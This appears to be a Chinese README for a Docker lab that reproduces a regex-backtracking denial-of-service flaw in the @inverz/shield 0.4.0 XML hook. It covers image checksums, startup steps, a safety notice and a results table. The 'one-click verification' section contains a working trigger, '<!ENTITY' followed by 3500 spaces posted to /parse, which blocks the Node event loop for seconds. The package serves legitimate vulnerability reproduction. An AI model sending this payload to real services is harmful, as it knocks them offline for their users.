# @inverz/shield 0.4.0 — CVE-2026-160126 复现环境

最小复现镜像：Node.js 22.24.0 + `@inverz/shield@0.4.0`（默认配置，挂载 `shield.middleware()`）+ `libxmljs2@0.37.0`。
未认证 `POST /parse`（XML）进入 `libxml.parseXml()`，shield 的 libxmljs hook 在检查 parser options 之前执行
`ENTITY` 正则；`<!ENTITY` 后跟大量空格触发三次回溯，阻塞 Node 事件循环。详细结论与证据见
`REPORT-CVE-2026-160126.md`。

## 交付物

- 镜像 tar：`inverz-shield_0.4.0_day058.tar`，位于项目目录之外的交付目录 `/home/wsl/chat/docker_tar/`
  （不在本交付目录内；校验和以 `MANIFEST.json` 的 `image.tar_sha256` / `image.tar_bytes` 为准）。
  - 大小：132416512 字节；sha256：`75d4dd99eada6901755607485e1a6abf147704eea8c1a56ceddfd0d160b665da`。
- 镜像 tag：`inverz-shield:0.4.0-day058`；digest：`sha256:8bd0c9f6a4da05daadbf19e2e95a85e42219435769486477a27632b8681df196`
  （role=`repro`，`docker image inspect` 的 `.Id` 与之相同）。
- 三件套：`poc/cve-2026-160126.py`、`evidence/CVE-2026-160126.pcap`（66 帧）、`REPORT-CVE-2026-160126.md`。
- 扩展候选文档：`docs/CVE-2026-160126-nvd-candidates.md`（本次无已选候选）。

## 导入与启动

```bash
# 1) 校验 tar（对照 MANIFEST.json 的 tar_sha256 / tar_bytes）
sha256sum /home/wsl/chat/docker_tar/inverz-shield_0.4.0_day058.tar
stat -c%s /home/wsl/chat/docker_tar/inverz-shield_0.4.0_day058.tar
# 或自发现：sha256sum <交付tar目录>/*.tar

# 2) 导入镜像
docker load -i /home/wsl/chat/docker_tar/inverz-shield_0.4.0_day058.tar
docker image inspect --format '{{.Id}} {{.Size}}' inverz-shield:0.4.0-day058

# 3) 启动（-P 随机映射宿主端口，每次重建都会变化，必须 docker port 现查）
docker run -itdP --name inverz-shield-day058 inverz-shield:0.4.0-day058
docker port inverz-shield-day058 8080/tcp
PORT=$(docker port inverz-shield-day058 8080/tcp | head -1 | awk -F: '{print $NF}')
curl --noproxy '*' "http://127.0.0.1:${PORT}/health"
# 期望：{"ok":true,"service":"inverz-shield-xml-lab","shield":"0.4.0","libxmljs2":"0.37.0",...}
```

- 容器内端口：`8080/tcp`；进程以 uid 1000 运行；无额外环境变量必需（可用 `PORT` 覆盖监听端口）。
- 默认凭据：无（服务按设计不设认证，与公告“未认证远程攻击者”一致）。

## 一键验证

```bash
# 基线：正常 XML 应毫秒级返回 200
curl --noproxy '*' -X POST -H 'Content-Type: application/xml' \
     --data '<root><item>hello</item></root>' "http://127.0.0.1:${PORT}/parse"
# 期望：{"ok":true,"root":"root","input_bytes":31,"parse_ms":...}

# 触发（会阻塞事件循环数秒，属预期现象）：末尾打印 HTTP 400 与耗时
python3 -c 'print("<!ENTITY" + " "*3500, end="")' \
  | curl --noproxy '*' -sS -w '\ntime_total=%{time_total}s\n' -X POST \
         -H 'Content-Type: application/xml' --data-binary @- "http://127.0.0.1:${PORT}/parse"
# 期望：数秒后返回 400，body 中 parse_ms 为数千毫秒
```

正式证据验证（在交付目录根执行）：

```bash
bash /path/to/vul/kit/scripts/repro-verify.sh poc/cve-2026-160126.py \
     --target "http://127.0.0.1:${PORT}" --cve CVE-2026-160126 \
     --capture-port "${PORT}" --force --update-manifest
# 末行 REPRO_VERIFY: PASS；MANIFEST 的 nonce/pcap_sha256/pcap_packets 随之更新
```

## 已知现象

- `POST /parse` 发送 `<!ENTITY` + 大量空格时，请求会卡住数秒后才返回 400（libxml2 报
  `Extra content at the end of the document`）——这是漏洞触发本身，不是镜像故障；期间并发的
  `GET /health` 同样被延迟，触发结束后恢复。
- 耗时随载荷空格数的三次方增长，并受 CPU/JIT 影响有波动：3000 空格实测约 3.3–7.5 s，3500 空格约 5.2 s；
  短输入（如 32 个空格）仅毫秒级。
- shield 启动横幅与日志已关闭（`init({ banner: false, log: false })`），容器日志只有一行 `[lab] ...`。
- 镜像基于 `scratch`，只含 node 二进制、共享库、运行期 `node_modules`（2.3 MB）与 `server.js`；
  不含 shell/curl 等工具，排障请在宿主机进行。

## 镜像瘦身审计

- `slimming.profile`：`repro-rebuild`
- `before_bytes`：659995874（单阶段 `Dockerfile.before` 基线，含构建工具与完整依赖）
- `after_bytes`：132306518（最终镜像，`docker image inspect` 实测）
- `methods`：`multi-stage-build, scratch-runtime, slim-base, npm-omit-dev, node-modules-prune, libxmljs2-source-prune`
- `verified_digest`：`sha256:8bd0c9f6a4da05daadbf19e2e95a85e42219435769486477a27632b8681df196`

## 安全声明

- 本镜像是漏洞复现实验环境：**无认证、无速率限制加固**，仅用于本地/隔离网络验证；
  严禁暴露到公网或不可信网络。默认 `-P` 会发布到宿主所有接口，请仅在受控环境使用，
  或加 `-p 127.0.0.1:<端口>:8080` 限制到本机。
- 实验结束后清理：`docker rm -f inverz-shield-day058`。

## 这个环境不展示什么（边界）

- 只演示 CVE-2026-160126 的单次事件循环阻塞；不演示进程崩溃、内存破坏或持续压测下的级联影响。
- 只包含受影响版本 `@inverz/shield@0.4.0`；未附带 0.4.1 修复版对照镜像（修复内容见报告中的源码 diff）。
- 应用只有 `/health` 与 `/parse` 两条路由；其他 shield 防护路径/框架适配器未覆盖。

## 状态表

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-160126 | PASS | 66 | evidence/CVE-2026-160126.pcap | poc/cve-2026-160126.py | REPORT-CVE-2026-160126.md | benign /parse HTTP 200 in 1.7ms; trigger <!ENTITY+3500spaces HTTP 400 in 5184.8ms (server parse_ms=5181.928); concurrent /health delayed 4685.1ms vs baseline 3.8ms => Node event loop blocked |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
